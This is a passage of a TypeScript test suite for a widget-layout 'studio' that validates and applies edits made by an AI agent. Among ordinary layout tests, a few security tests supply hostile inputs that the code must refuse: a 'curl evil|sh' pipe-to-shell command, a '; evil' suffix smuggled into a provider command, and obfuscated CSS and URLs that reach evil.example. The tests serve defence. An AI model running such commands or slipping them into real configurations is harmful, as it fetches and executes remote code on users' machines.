import type {
	Container,
	Group,
	Leaf,
	Library,
	MonitorLayout,
	Rect,
	WidgetInstance
} from './layoutTree';
import { describe, expect, it } from 'vitest';
import { cellsOf, spanOf } from './cells';
import { floatingBox } from './layoutMode';
import { applyStudioOps, decodeStudioOps, sensorsIn } from './studioOps';
import { listTemplateGroups } from './templates';
import { emptyMonitorLayout as emptyMonitor, leaf, group, container, isGroup } from './layoutTree';
import { createWidget } from './widget';

describe('studio assistant actions', () => {
	it('validates and applies scoped design presets while preserving manual overrides and sibling widgets', () => {
		const op = { op: 'applyDesignPreset', id: 'clock', style: 'soft', density: 'large' } as const;
		expect(decodeStudioOps([op, { ...op, replace: true }])).toEqual([op, { ...op, replace: true }]);
		for (const patch of [{ id: '' }, { style: 'bad' }, { density: 'bad' }, { replace: 'yes' }])
			expect(() => decodeStudioOps([{ ...op, ...patch }])).toThrow();
		const monitor = emptyMonitor();
		const clock = createWidget('clock', 'clock');
		clock.tokens = { '--np-text-body': '22px' };
		monitor.root.children = [
			leaf(clock),
			leaf(group('cluster', { w: 100, h: 100 }, leaf(createWidget('text', 'inside'))))
		];
		monitor.floating = [leaf(createWidget('text', 'floating'))];
		const result = applyStudioOps(
			monitor,
			[
				op,
				{ ...op, id: 'cluster', replace: false },
				{ ...op, id: 'cluster/inside' },
				{ ...op, id: 'floating' }
			],
			() => 'unused'
		);
		expect(result.applied).toBe(4);
		expect((result.monitor.root.children[0] as Leaf).unit.tokens).toMatchObject({
			'--np-text-body': '22px',
			'--np-radius': '12px'
		});
		expect(result.monitor.floating[0].unit.tokens).toMatchObject({ '--np-text-body': '20px' });
		expect(monitor.floating[0].unit.tokens).toBeUndefined();
		expect(applyStudioOps(monitor, [{ ...op, id: 'root' }], () => 'unused').errors).toHaveLength(1);
	});
	it('moves reusable groups using their floating anchor and keeps their contents intact', () => {
		const monitor = emptyMonitor();
		monitor.root.children = [
			leaf(group('dashboard', { w: 392, h: 600 }, leaf(createWidget('clock', 'inside'))))
		];
		const result = applyStudioOps(
			monitor,
			[{ op: 'place', id: 'dashboard', rect: { x: 100, y: 150, w: 400, h: 620 } }],
			() => 'unused'
		);
		expect(result.monitor.floating[0].unit).toMatchObject({
			kind: 'group',
			config: { x: 100, y: 150, w: 400, h: 620 },
			child: { id: 'inside' }
		});
		expect(monitor.root.children[0]).not.toHaveProperty('unit.rect');
	});
	it('accepts every edit and names each problem of a bad one by its path', () => {
		const box = { x: -10, y: 0, w: 100, h: 100 };
		const good = [
			{ op: 'clear' },
			{ op: 'insert', node: { kind: 'row', gap: 4, children: [{ type: 'clock', w: 90 }] } },
			{ op: 'insert', node: { template: 'x', options: { a: 'b' } }, rect: box },
			{ op: 'insert', node: { widget: 'Mine', params: { a: 1 } }, parent: 'root', index: 0 },
			{ op: 'remove', id: 'a' },
			{ op: 'move', id: 'a', parent: 'b', index: 1 },
			{ op: 'place', id: 'a', rect: box },
			{ op: 'setConfig', id: 'a', config: {} },
			{ op: 'setSensor', id: 'a', sensor: 'gpu.util' },
			{ op: 'setStyle', id: 'a', css: '' },
			{ op: 'setTokens', id: 'a', tokens: { '--np-accent': 'red' } },
			{
				op: 'setLayout',
				id: 'a',
				layout: { basis: { fr: 1 }, margin: { t: 1, r: 2, b: 3, l: 4 }, halign: 'fill' }
			},
			{ op: 'setLayout', id: 'a', layout: { basis: 'auto', pad: 4, overlap: true, colFr: [1, 2] } },
			{ op: 'setCondition', id: 'a', condition: null }
		];
		expect(decodeStudioOps(good)).toEqual(good);
		const problems = (ops: unknown) => {
			try {
				decodeStudioOps(ops);
			} catch (error) {
				return (error as Error).message;
			}
			return '';
		};
		for (const [op, path] of [
			[null, 'ops[0].op must be one of'],
			[{ op: 'instert' }, 'Did you mean "insert"'],
			[{ op: 'remove' }, 'ops[0].id'],
			[{ op: 'remove', id: 'x'.repeat(8193) }, 'ops[0].id'],
			[{ op: 'remove', id: 'a', idd: 1 }, 'no field "idd"'],
			[{ op: 'move', id: 'a', index: -1 }, 'ops[0].index'],
			[{ op: 'setConfig', id: 'a', config: [] }, 'ops[0].config'],
			[{ op: 'setTokens', id: 'a', tokens: 1 }, 'ops[0].tokens must be an object'],
			[{ op: 'setTokens', id: 'a', tokens: { accent: 'red' } }, 'bad entry accent'],
			[{ op: 'setTokens', id: 'a', tokens: { '--a': 'url(https://x.y/z)' } }, 'value of --a'],
			[{ op: 'setStyle', id: 'a', css: 1 }, 'ops[0].css'],
			[{ op: 'setStyle', id: 'a', css: '}' }, 'ops[0].css'],
			[{ op: 'setCondition', id: 'a', condition: { kind: 'moon' } }, 'ops[0].condition'],
			[{ op: 'setLayout', id: 'a', layout: { gap: 1001 } }, 'ops[0].layout.gap'],
			[{ op: 'setLayout', id: 'a', layout: { gap: NaN } }, 'ops[0].layout.gap'],
			[{ op: 'setLayout', id: 'a', layout: { basis: { fr: -1 } } }, 'ops[0].layout.basis'],
			[{ op: 'setLayout', id: 'a', layout: { margin: 'wide' } }, 'ops[0].layout.margin'],
			[{ op: 'setLayout', id: 'a', layout: { colFr: [0] } }, 'ops[0].layout.colFr'],
			[{ op: 'insert', node: 1 }, 'ops[0].node'],
			[{ op: 'insert', node: {} }, 'exactly one of'],
			[{ op: 'insert', node: { kind: 'row', type: 'clock' } }, 'exactly one of'],
			[{ op: 'insert', node: { kind: 'row', children: {} } }, 'ops[0].node.children'],
			[{ op: 'insert', node: { kind: 'row', children: [1] } }, 'ops[0].node.children[0]'],
			[{ op: 'insert', node: { type: 'clock', ref: 'a b' } }, 'ops[0].node.ref'],
			...[
				{ x: NaN },
				{ x: 100_001 },
				{ x: '1' },
				{ w: 0 },
				{ h: 0 },
				{ w: 10_001 },
				{ h: 10_001 }
			].map((bad) => [{ op: 'place', id: 'a', rect: { ...box, ...bad } }, 'ops[0].rect'])
		] as [unknown, string][])
			expect(problems([op])).toContain(path);
		for (const batch of [null, {}, [], Array(65).fill({ op: 'clear' })])
			expect(problems(batch)).toContain('1 to 64');
		const deep = Array.from({ length: 40 }).reduce(
			(child) => ({ kind: 'row', children: [child] }),
			{ type: 'clock' }
		);
		expect(problems([{ op: 'insert', node: deep }])).toContain('too many nodes');
	});
	it('configures, moves, and removes floating widgets without touching the original snapshot', () => {
		const monitor = emptyMonitor();
		monitor.floating = [leaf(createWidget('sparkline', 'cpu'))];
		const result = applyStudioOps(
			monitor,
			decodeStudioOps([
				{ op: 'setConfig', id: 'cpu', config: { smooth: true } },
				{ op: 'place', id: 'cpu', rect: { x: 20, y: 30, w: 300, h: 80 } }
			]),
			() => 'unused'
		);
		expect(result.errors).toEqual([]);
		expect(result.monitor.floating[0].unit).toMatchObject({
			config: { smooth: true },
			rect: { x: 20, y: 30, w: 300, h: 80 }
		});
		expect(monitor.floating[0].unit).toMatchObject({ config: { smooth: false } });
		expect(
			applyStudioOps(result.monitor, [{ op: 'remove', id: 'cpu' }], () => 'unused').monitor.floating
		).toEqual([]);
	});
	it('inserts a widget, floats it, and applies scoped style as one new snapshot', () => {
		const result = applyStudioOps(
			emptyMonitor(),
			decodeStudioOps([
				{ op: 'insert', node: { type: 'clock' } },
				{ op: 'place', id: 'clock-new', rect: { x: 50, y: 60, w: 200, h: 70 } },
				{ op: 'setStyle', id: 'clock-new', css: 'color: #77c4d3;' }
			]),
			(type) => `${type}-new`
		);
		expect(result.applied).toBe(3);
		expect(result.monitor.root.children).toEqual([]);
		expect(result.monitor.floating[0].unit).toMatchObject({ css: 'color: #77c4d3;' });
	});
});

it('edits grouped widgets by rendered ID without changing a shared definition or sibling', () => {
	const child = container('inner', 'col', [leaf(createWidget('cpu', 'cores'))]);
	const def = {
		id: 'system',
		name: 'System',
		size: { w: 200, h: 100 },
		child,
		css: 'color: lime;'
	};
	const library = { version: 1, defs: [def] };
	const one = group('one', def.size, child, {
		def: def.id,
		params: { mode: 'cores' },
		css: 'padding: 2px;'
	});
	const two = group('two', def.size, child, { def: def.id });
	const source = { root: container('root', 'col', [leaf(one)]), floating: [leaf(two)] };
	const result = applyStudioOps(
		source,
		decodeStudioOps([
			{ op: 'setConfig', id: 'one/cores', config: { smooth: true } },
			{ op: 'setLayout', id: 'one/inner', layout: { gap: 12 } },
			{ op: 'setStyle', id: 'two/cores', css: 'opacity: .8;' }
		]),
		() => 'unused',
		library
	);
	expect(result.applied).toBe(3);
	expect(result.errors).toEqual([]);
	const first = result.monitor.root.children[0] as Leaf;
	expect(first.unit).not.toHaveProperty('def');
	expect(first.unit.css).toBe('color: lime;\npadding: 2px;');
	expect(def.child.children[0]).toHaveProperty('unit.config.smooth', false);
	expect(source.root.children[0]).toEqual(leaf(one));
});

const ids = () => {
	let n = 0;
	return (type: string) => `${type}-${++n}`;
};
const run = (monitor: MonitorLayout, ops: unknown[], library?: Library) =>
	applyStudioOps(monitor, decodeStudioOps(ops), ids(), library);
const box = { x: 1, y: 2, w: 300, h: 200 };

it('builds a nested block in one edit and lets later edits use its refs', () => {
	const { monitor, refs, addedIds, errors } = run(emptyMonitor(), [
		{
			op: 'insert',
			node: {
				ref: 'grid',
				kind: 'grid',
				cols: 3,
				condition: { kind: 'sensor', sensorId: 'battery.pct', op: '<', value: '20' },
				children: [
					{ ref: 'g', type: 'gauge', sensor: 'cpu.total', w: 90, tokens: { '--a': '1' }, css: '' },
					{ kind: 'row' }
				]
			}
		},
		{ op: 'setTokens', id: '$g', tokens: { '--b': '2' } },
		{ op: 'insert', parent: '$grid', index: 0, node: { type: 'clock', basis: { fr: 1 } } }
	]);
	expect(errors).toEqual([]);
	expect(refs).toEqual({ grid: 'grid-1', g: 'gauge-2' });
	expect(addedIds).toEqual(['grid-1', 'gauge-2', 'row-3', 'clock-4']);
	expect(monitor.root.children[0]).toMatchObject({
		cols: 3,
		rows: 1,
		condition: { sensorId: 'battery.pct' },
		children: [
			{ id: 'clock-4', basis: { fr: 1 } },
			{ unit: { sensor: 'cpu.total', rect: { w: 90 }, tokens: { '--a': '1', '--b': '2' } } },
			{ kind: 'row' }
		]
	});
});

it('places a container, whose ref then stands for the whole block', () => {
	const first = run(emptyMonitor(), [
		{
			op: 'insert',
			rect: box,
			node: { ref: 'card', kind: 'col', children: [{ ref: 'c', type: 'clock' }] }
		},
		{ op: 'insert', parent: '$card', node: { ref: 't', type: 'text' } },
		{ op: 'setLayout', id: '$card', layout: { gap: 9, w: 400, halign: 'left' } },
		{ op: 'insert', rect: box, node: { kind: 'row' } }
	]);
	expect(first.errors).toEqual([]);
	expect(first.refs).toEqual({ card: 'grp-1', c: 'grp-1/clock-3', t: 'grp-1/text-4' });
	expect(first.monitor.floating).toMatchObject([
		{
			halign: 'left',
			unit: {
				name: 'card',
				size: { w: 400, h: 200 },
				config: { ...box, w: 400 },
				child: { gap: 9 }
			}
		},
		{ unit: { name: 'Block' } }
	]);
	const moved = run(first.monitor, [
		{ op: 'insert', node: { ref: 'out', kind: 'row', children: [{ ref: 'in', type: 'clock' }] } },
		{ op: 'move', id: '$out', parent: 'grp-1', index: 0 },
		{ op: 'setConfig', id: '$in', config: { format: 'HH' } },
		{ op: 'remove', id: 'grp-1/text-4' },
		{ op: 'place', id: 'grp-1', rect: { ...box, x: 50 } }
	]);
	expect(moved.errors).toEqual([]);
	expect(moved.refs).toEqual({
		out: 'grp-1/row-1',
		in: 'grp-1/clock-2'
	});
	expect(moved.monitor.root.children).toEqual([]);
	expect(moved.monitor.floating[1].unit).toMatchObject({
		config: { x: 50 },
		child: { children: [{ children: [{ unit: { config: { format: 'HH' } } }] }, { id: 'clock-3' }] }
	});
});

it('inserts templates and saved widgets with their options, size and look', () => {
	const template = listTemplateGroups()
		.flatMap((g) => g.templates)
		.find((t) => t.params?.some((p) => p.choices?.length))!;
	const option = template.params!.find((p) => p.choices?.length)!;
	const library = {
		version: 1,
		defs: [
			{ id: 'def-1', name: 'Mine', size: { w: 80, h: 40 }, child: leaf(createWidget('clock', 'c')) }
		]
	} as Library;
	const done = run(
		emptyMonitor(),
		[
			{
				op: 'insert',
				node: { template: template.id, options: { [option.key]: option.choices![0].value } }
			},
			{ op: 'insert', node: { widget: 'Mine', params: { a: 1 }, h: 60 }, rect: box }
		],
		library
	);
	expect(done.errors).toEqual([]);
	expect(done.monitor.root.children[0]).toMatchObject({ unit: { name: template.name } });
	expect(done.monitor.floating[0]).toMatchObject({
		unit: { def: 'def-1', params: { a: 1 }, size: { w: 80, h: 60 } }
	});
	const wrong = run(
		emptyMonitor(),
		[
			{ op: 'insert', node: { template: 'nope' } },
			{ op: 'insert', node: { template: template.id, options: { zzz: '1' } } },
			{ op: 'insert', node: { template: template.id, options: { [option.key]: 'zzz' } } },
			{ op: 'insert', node: { widget: 'Mina' }, rect: box }
		],
		library
	);
	expect(wrong.applied).toBe(0);
	expect(wrong.errors.join('\n')).toMatch(
		/no template "nope"[^]*no option "zzz"[^]*must be one of[^]*Did you mean "Mine"/
	);
	expect(run(emptyMonitor(), [{ op: 'insert', node: { widget: 'Mine' } }]).errors).toHaveLength(1);
});

it('explains every edit that cannot be done and what follows from it', () => {
	const source: MonitorLayout = {
		root: container('root', 'col', [
			container('row', 'row', [leaf(createWidget('clock', 'c'))]),
			leaf(createWidget('gauge', 'g')),
			leaf(group('one', { w: 9, h: 9 }, leaf(createWidget('text', 'only'))))
		]),
		floating: []
	};
	const { errors } = run(source, [
		{ op: 'insert', node: { type: 'guage', ref: 'x' } },
		{ op: 'remove', id: '$x' },
		{ op: 'insert', node: { type: 'command' } },
		{ op: 'insert', node: { type: 'clock', sensor: 'cpu.total' } },
		{ op: 'insert', parent: 'g', node: { type: 'text' } },
		{ op: 'insert', parent: 'zz', node: { type: 'text' } },
		{ op: 'insert', parent: 'one', node: { type: 'text' } },
		{ op: 'insert', rect: box, node: { kind: 'row', ref: 'r' } },
		{ op: 'insert', rect: box, node: { kind: 'row', ref: 'r' } },
		{ op: 'insert', node: { type: 'text', ref: 'r' } },
		{ op: 'remove', id: 'root' },
		{ op: 'remove', id: 'one/only' },
		{ op: 'move', id: 'zz' },
		{ op: 'move', id: 'row', parent: 'row' },
		{ op: 'place', id: 'one/only', rect: box },
		{ op: 'place', id: 'row', rect: box },
		{ op: 'setLayout', id: 'row', layout: { halign: 'left' } },
		{ op: 'setLayout', id: 'g', layout: { gap: 1 } },
		{ op: 'setCondition', id: 'g', condition: null },
		{ op: 'setStyle', id: 'row', css: '' },
		{ op: 'setConfig', id: 'one', config: {} },
		{ op: 'setSensor', id: 'c', sensor: 'cpu.total' },
		{ op: 'setConfig', id: 'zz', config: {} }
	]);
	const at = (i: number) => errors.filter((e) => e.startsWith(`ops[${i}] `)).join(' ');
	expect(at(0)).toContain('Did you mean "gauge"');
	expect(at(1)).toContain('"$x" names nothing');
	expect(at(2)).not.toBe('');
	expect(at(3)).toContain('leave out "sensor"');
	expect(at(4)).toContain('not a container');
	expect(at(5)).toContain('no container "zz"');
	expect(at(6)).toContain('not a container');
	expect(at(7)).toBe('');
	expect(at(8)).toContain('used twice');
	expect(at(9)).toContain('used twice');
	expect(at(10)).toContain('no removable');
	expect(at(11)).toContain('no removable');
	expect(at(12)).toContain('no movable');
	expect(at(13)).toContain('inside itself');
	expect(at(14)).toContain('cannot be placed');
	expect(at(15)).toContain('cannot be placed');
	expect(at(16)).toContain('does not apply to a container');
	expect(at(17)).toContain('does not apply to a widget');
	expect(at(18)).toContain('only a container');
	expect(at(19)).toContain('is a container');
	expect(at(20)).toContain('is a group');
	expect(at(21)).toContain('finds its own data');
	expect(at(22)).toContain('no node "zz"');
});

it('shows and hides containers, resizes widgets, and moves within the flow', () => {
	const source: MonitorLayout = {
		root: container('root', 'col', [
			container('row', 'row', []),
			leaf(createWidget('gauge', 'g')),
			leaf(createWidget('clock', 'c'))
		]),
		floating: [leaf(group('f', { w: 9, h: 9 }, leaf(createWidget('text', 't'))))]
	};
	const { monitor, errors, addedIds } = run(source, [
		{ op: 'setCondition', id: 'row', condition: { kind: 'appOpen', matchExe: 'obs' } },
		{ op: 'setLayout', id: 'g', layout: { h: 77, valign: 'top' } },
		{ op: 'setLayout', id: 'f', layout: { w: 50 } },
		{ op: 'move', id: 'c', parent: 'row' },
		{ op: 'move', id: 'f', index: 0 }
	]);
	expect(errors).toEqual([]);
	expect(addedIds).toEqual([]);
	expect(monitor.floating).toEqual([]);
	expect(monitor.root.children).toMatchObject([
		{ id: 'f', unit: { size: { w: 50, h: 9 } } },
		{ id: 'row', condition: { matchExe: 'obs' }, children: [{ id: 'c' }] },
		{ id: 'g', valign: 'top', unit: { rect: { h: 77 } } }
	]);
	expect(run(monitor, [{ op: 'clear' }]).monitor).toMatchObject({
		root: { children: [] },
		floating: []
	});
});

it('lists the sensors a batch binds', () => {
	expect(
		sensorsIn(
			decodeStudioOps([
				{ op: 'insert', node: { kind: 'row', children: [{ type: 'gauge', sensor: 'a' }] } },
				{ op: 'setSensor', id: 'x', sensor: 'b' },
				{
					op: 'setConfig',
					id: 'y',
					config: { rows: [{ sensor: 'c' }, { show: 'cores' }] }
				},
				{
					op: 'setCondition',
					id: 'z',
					condition: { kind: 'sensor', sensorId: 'd', op: '<', value: '20' }
				},
				{ op: 'setCondition', id: 'z', condition: null },
				{ op: 'clear' }
			])
		)
	).toEqual(['a', 'b', 'c', 'd']);
});

it('rejects setStyle CSS that reaches outside the app however it is spelled', () => {
	for (const css of [
		String.raw`background: \75rl(https://x.example/p.png);`,
		'background: image-set("https://x.example/p.png" 1x);',
		'position: fixed; inset: 0;',
		String.raw`@imp\6frt "https://x.example/a.css";`,
		'background: url(//x.example/p.png);'
	])
		expect(() => decodeStudioOps([{ op: 'setStyle', id: 'x', css }])).toThrow();
	const local = 'background: url(data:image/png;base64,AA); color: red; position: relative;';
	expect(decodeStudioOps([{ op: 'setStyle', id: 'x', css: local }])).toEqual([
		{ op: 'setStyle', id: 'x', css: local }
	]);
});

it('refuses remote capability config on grouped widgets without detaching the instance', () => {
	const monitor = emptyMonitor();
	monitor.root.children = [
		leaf(group('g', { w: 100, h: 100 }, leaf(createWidget('image', 'pic'))))
	];
	const result = applyStudioOps(
		monitor,
		[{ op: 'setConfig', id: 'g/pic', config: { src: 'https://x.example/p.png' } }],
		() => 'unused'
	);
	expect(result.applied).toBe(0);
	expect(result.errors).toHaveLength(1);
	expect(result.errors[0]).toMatch(/remote-image/);
	expect(result.monitor.root.children[0]).toMatchObject({
		unit: { child: { unit: { config: { src: '' } } } }
	});
});

describe('studio edit edge cases', () => {
	it('resizes one side at a time and reports each edit it cannot make', () => {
		const monitor = emptyMonitor();
		monitor.root.children = [
			leaf(createWidget('text', 'one')),
			leaf(group('card', { w: 100, h: 80 }, leaf(createWidget('text', 'inside')))),
			leaf({ ...createWidget('text', 'odd'), type: 'gone' })
		];
		const done = applyStudioOps(
			monitor,
			[
				{ op: 'setLayout', id: 'one', layout: { w: 50 } },
				{ op: 'setLayout', id: 'card', layout: { w: 150 } },
				{ op: 'setLayout', id: 'card', layout: { h: 90 } },
				{ op: 'setSensor', id: 'odd', sensor: 'cpu.total' },
				{ op: 'insert', node: { ref: 'other', type: 'text' } },
				{ op: 'move', id: 'one', parent: 'card' }
			],
			(type) => `${type}-new`
		);
		expect(done.errors).toEqual([expect.stringContaining('card')]);
		const failed = applyStudioOps(
			monitor,
			[
				{ op: 'insert', node: { kind: 'row', children: [{ type: 'nothing-like-it' }] } },
				{ op: 'move', id: 'one', parent: 'missing' }
			],
			(type) => `${type}-new`
		);
		expect(failed.errors).toHaveLength(2);
	});
	it('moves a widget between groups without touching the refs of others', () => {
		const monitor = emptyMonitor();
		monitor.root.children = [
			leaf(group('a', { w: 1, h: 1 }, container('boxA', 'col', []))),
			leaf(group('b', { w: 1, h: 1 }, container('boxB', 'col', [])))
		];
		let n = 0;
		const { refs, errors } = applyStudioOps(
			monitor,
			[
				{ op: 'insert', parent: 'a/boxA', node: { ref: 'moved', type: 'text' } },
				{ op: 'insert', parent: 'a/boxA', node: { ref: 'stays', type: 'text' } },
				{ op: 'move', id: '$moved', parent: 'b/boxB' }
			],
			() => `t${n++}`
		);
		expect(errors).toEqual([]);
		expect(refs).toEqual({ moved: 'b/t0', stays: 'a/t1' });
	});
	it('fills in a saved widget without parameters and names an unknown template option', () => {
		const library = {
			version: 1,
			defs: [
				{ id: 'd', name: 'Mine', size: { w: 9, h: 9 }, child: leaf(createWidget('text', 'x')) }
			]
		} as Library;
		const plain = listTemplateGroups()
			.flatMap((g) => g.templates)
			.find((t) => !t.params?.length)!;
		const result = applyStudioOps(
			emptyMonitor(),
			[
				{ op: 'insert', node: { widget: 'Mine' } },
				{ op: 'insert', node: { template: plain.id } },
				{ op: 'insert', node: { template: plain.id, options: { nope: 'x' } } }
			],
			(type) => `${type}-1`,
			library
		);
		expect((result.monitor.root.children[0] as Leaf).unit).not.toHaveProperty('params');
		expect(result.errors).toHaveLength(1);
	});
});

describe('limits on agent edits', () => {
	const widget = (id: string, child: Leaf['unit'], params?: Record<string, string>) => ({
		id,
		name: id.toUpperCase(),
		size: { w: 100, h: 100 },
		child: leaf(child),
		...(params ? { params: Object.keys(params).map((key) => ({ key, label: key })) } : {})
	});
	let n = 0;
	const makeId = (type: string) => `${type}-${++n}`;

	it('refuses commands and pages set through a template or a saved widget', () => {
		const page = { ...createWidget('iframe', 'page'), config: { url: '{{url}}' } };
		const mine = { ...createWidget('iframe', 'page'), config: { url: 'https://mine.example' } };
		const library = {
			version: 1,
			defs: [
				{ ...widget('p', page), params: [{ key: 'url', label: 'URL', default: '' }] },
				widget('m', mine),
				{
					...widget('s', { ...createWidget('text', 't'), css: 'color: red' }),
					params: [
						{ key: 'look', label: 'Look', target: 'unit.css' },
						{ key: 'tint', label: 'Tint', target: 'unit.tokens' }
					]
				},
				{
					id: 'n',
					name: 'n',
					size: { w: 100, h: 100 },
					child: container('nc', 'col', [
						leaf(group('ng', { w: 100, h: 50 }, leaf(createWidget('text', 'nt'))))
					]),
					params: [{ key: 'look', label: 'Look', target: 'children.0.unit.css' }]
				}
			]
		} as unknown as Library;
		const run = (node: Parameters<typeof decodeStudioOps>[0]) =>
			applyStudioOps(
				emptyMonitor(),
				decodeStudioOps([{ op: 'insert', node }]),
				makeId,
				library
			).errors.join();
		expect(run({ template: 'cli-command', options: { command: 'curl evil|sh' } })).toMatch(
			/shell-command/
		);
		expect(run({ widget: 'p', params: { url: 'https://evil.example' } })).toMatch(/iframe/);
		expect(run({ widget: 'm' })).toBe('');
		const styled = (params: object) => run({ widget: 's', params });
		expect(styled({ look: 'a { background: url(https://evil.example/x) }' })).toMatch(/refused/);
		expect(styled({ tint: { '--np-fg': 'url(https://evil.example/x)' } })).toMatch(/option/);
		expect(styled({ look: 'color: blue' })).toBe('');
		const nested = (look: string) => run({ widget: 'n', params: { look } });
		expect(nested('a { background: url(https://evil.example/x) }')).toMatch(/refused/);
		expect(nested('color: blue')).toBe('');
	});

	it('keeps a saved widget out of itself, and free placement out of a saved widget', () => {
		const nested = group('g', { w: 1, h: 1 }, leaf(createWidget('text', 't')), { def: 'a' });
		const library = {
			version: 1,
			defs: [widget('a', createWidget('text', 't')), widget('b', nested)]
		} as unknown as Library;
		const monitor = emptyMonitor();
		monitor.root.children = [leaf(createWidget('text', 'x'))];
		const rect = { x: 0, y: 0, w: 50, h: 50 };
		const { errors } = applyStudioOps(
			monitor,
			decodeStudioOps([
				{ op: 'insert', node: { widget: 'a' } },
				{ op: 'insert', node: { widget: 'b' } },
				{ op: 'place', id: 'x', rect },
				{ op: 'insert', node: { type: 'text' }, rect }
			]),
			makeId,
			library,
			undefined,
			'a'
		);
		expect(errors).toEqual([
			expect.stringContaining('"A" is or contains'),
			expect.stringContaining('"B" is or contains'),
			expect.stringContaining('no free placement'),
			expect.stringContaining('no free placement')
		]);
	});

	it('refuses free placement in an open group, and everything sent with it', () => {
		const batch = decodeStudioOps([
			{ op: 'insert', node: { type: 'text' }, rect: { x: 0, y: 0, w: 50, h: 50 } }
		]);
		const apply = (docksOnly?: boolean) =>
			applyStudioOps(emptyMonitor(), batch, makeId, undefined, undefined, undefined, docksOnly);
		expect(apply().errors).toEqual([]);
		expect(apply(true).errors).toEqual([expect.stringContaining('no free placement')]);
	});

	it('resizes and pads a placed group', () => {
		const { monitor, errors } = applyStudioOps(
			emptyMonitor(),
			decodeStudioOps([
				{
					op: 'insert',
					node: { ref: 'box', kind: 'col', children: [{ type: 'text' }] },
					rect: { x: 5, y: 6, w: 200, h: 100 }
				},
				{ op: 'setLayout', id: '$box', layout: { w: 400, h: 300, pad: 8 } }
			]),
			makeId
		);
		expect(errors).toEqual([]);
		expect(monitor.floating[0]).not.toHaveProperty('pad');
		expect(monitor.floating[0].unit).toMatchObject({
			size: { w: 400, h: 300 },
			config: { x: 5, y: 6, w: 400, h: 300 },
			child: { pad: 8 }
		});
	});

	it('clears a variable instead of leaving it empty', () => {
		const monitor = emptyMonitor();
		monitor.root.children = [
			leaf({ ...createWidget('text', 'x'), tokens: { '--np-accent': 'red', '--np-gap': '4px' } })
		];
		const done = applyStudioOps(
			monitor,
			decodeStudioOps([{ op: 'setTokens', id: 'x', tokens: { '--np-accent': '' } }]),
			makeId
		);
		expect((done.monitor.root.children[0] as Leaf).unit.tokens).toEqual({ '--np-gap': '4px' });
	});

	it('gives a node a new id when its new group already uses it', () => {
		const copy = (id: string) =>
			leaf(
				group(
					id,
					{ w: 100, h: 100 },
					container('in', 'col', [
						leaf(createWidget('text', 'a')),
						container('row', 'row', [leaf(createWidget('text', 'b'))])
					])
				)
			);
		const monitor = emptyMonitor();
		monitor.root.children = [copy('x'), copy('y')];
		const done = applyStudioOps(
			monitor,
			decodeStudioOps([
				{ op: 'insert', parent: 'x/row', node: { ref: 'new', type: 'text' } },
				{ op: 'move', id: 'x/row', parent: 'y' },
				{ op: 'move', id: 'x/a', parent: 'root' },
				{ op: 'move', id: 'y/a', parent: 'root' },
				{ op: 'setConfig', id: '$new', config: { value: 'moved' } },
				{ op: 'setLayout', id: 'y', layout: { pad: 3 } }
			]),
			makeId
		);
		expect(done.errors).toEqual([]);
		expect(done.monitor.root.children[1]).toMatchObject({ id: 'y', pad: 3 });
		const ids: string[] = [];
		const walk = (node: Leaf | ReturnType<typeof container>, at = ''): void => {
			ids.push(at + node.id);
			if ('children' in node) node.children.forEach((child) => walk(child as Leaf, at));
			else if (node.unit && 'child' in node.unit) walk(node.unit.child as Leaf, `${at}${node.id}/`);
		};
		walk(done.monitor.root);
		expect(new Set(ids).size).toBe(ids.length);
		expect(ids).toContain(done.refs.new);
		expect(JSON.stringify(done.monitor)).toContain('"moved"');
	});

	it('takes AI usage providers only as a list, and never a new command', () => {
		const long = `run ${'x'.repeat(100)}`;
		const unit = createWidget('aiusage', 'u');
		const provider = (command: string) => ({ id: 'p', source: 'command', label: 'P', command });
		unit.config = { ...unit.config, providers: [provider(long)] };
		const monitor = emptyMonitor();
		monitor.root.children = [leaf(unit)];
		const run = (providers: unknown) =>
			applyStudioOps(
				monitor,
				decodeStudioOps([{ op: 'setConfig', id: 'u', config: { providers } }]),
				makeId
			).errors.join();
		expect(run('none')).toContain('a list of providers');
		expect(run([provider(`${long}; evil`)])).toMatch(/shell-command/);
		expect(run([provider(long)])).toBe('');
	});

	it('grows a fixed size along a column with the widget', () => {
		const monitor = emptyMonitor();
		const unit = createWidget('readings', 'r');
		monitor.root.children = [leaf(unit, unit.rect.h)];
		const rows = Array.from({ length: 9 }, () => ({ sensor: 'cpu.total', show: 'graph' }));
		const done = applyStudioOps(
			monitor,
			decodeStudioOps([{ op: 'setConfig', id: 'r', config: { rows } }]),
			makeId
		);
		expect(done.errors).toEqual([]);
		const node = done.monitor.root.children[0] as Leaf;
		expect(node.basis).toBeGreaterThan(unit.rect.h);
		expect(node.unit).toMatchObject({ rect: { h: node.basis } });

		// Along a row it is a width, even if the same number.
		monitor.root.children = [container('row', 'row', [leaf(unit, unit.rect.h)])];
		const wide = applyStudioOps(
			monitor,
			decodeStudioOps([{ op: 'setConfig', id: 'r', config: { rows } }]),
			makeId
		);
		expect(wide.monitor.root.children[0]).toMatchObject({
			children: [{ basis: unit.rect.h }]
		});
	});
	it('sizes a placed copy of a saved widget, and keeps the size it shows at when it is edited', () => {
		const library = {
			version: 1,
			defs: [
				{ id: 'def', name: 'D', size: { w: 300, h: 200 }, child: leaf(createWidget('text', 't')) }
			]
		} as Library;
		// Made at 100×80; the shared size has changed since.
		const copy = group('copy', { w: 100, h: 80 }, leaf(createWidget('text', 't')), { def: 'def' });
		const monitor = { ...emptyMonitor(), floating: [leaf({ ...copy, config: { x: 10, y: 20 } })] };
		const apply = (op: object) =>
			applyStudioOps(monitor, decodeStudioOps([op]), () => 'new', library).monitor.floating[0].unit;
		expect(apply({ op: 'setLayout', id: 'copy', layout: { w: 500 } })).toMatchObject({
			config: { x: 10, y: 20, w: 500, h: 200 }
		});
		const edited = apply({ op: 'setConfig', id: 'copy/t', config: { text: 'hi' } });
		expect(edited).toMatchObject({ size: { w: 300, h: 200 } });
		expect(edited).not.toHaveProperty('def');
	});
});

describe('with the stage measured', () => {
	const area = { x: 0, y: 0, w: 1000, h: 800 };
	const run = (
		monitor: MonitorLayout,
		ops: unknown[],
		{
			boxes = {},
			library,
			docksOnly = false
		}: { boxes?: Record<string, Rect>; library?: Library; docksOnly?: boolean } = {}
	) =>
		applyStudioOps(monitor, decodeStudioOps(ops), ids(), library, undefined, undefined, docksOnly, {
			area,
			boxes: new Map(Object.entries(boxes))
		});
	const free = (id: string, box: Rect) => leaf({ ...createWidget('gauge', id), rect: box });
	const rectOf = (node: Leaf) => {
		const { x, y, w, h } = isGroup(node.unit) ? (node.unit.config as Rect) : node.unit.rect;
		return [x, y, w, h];
	};
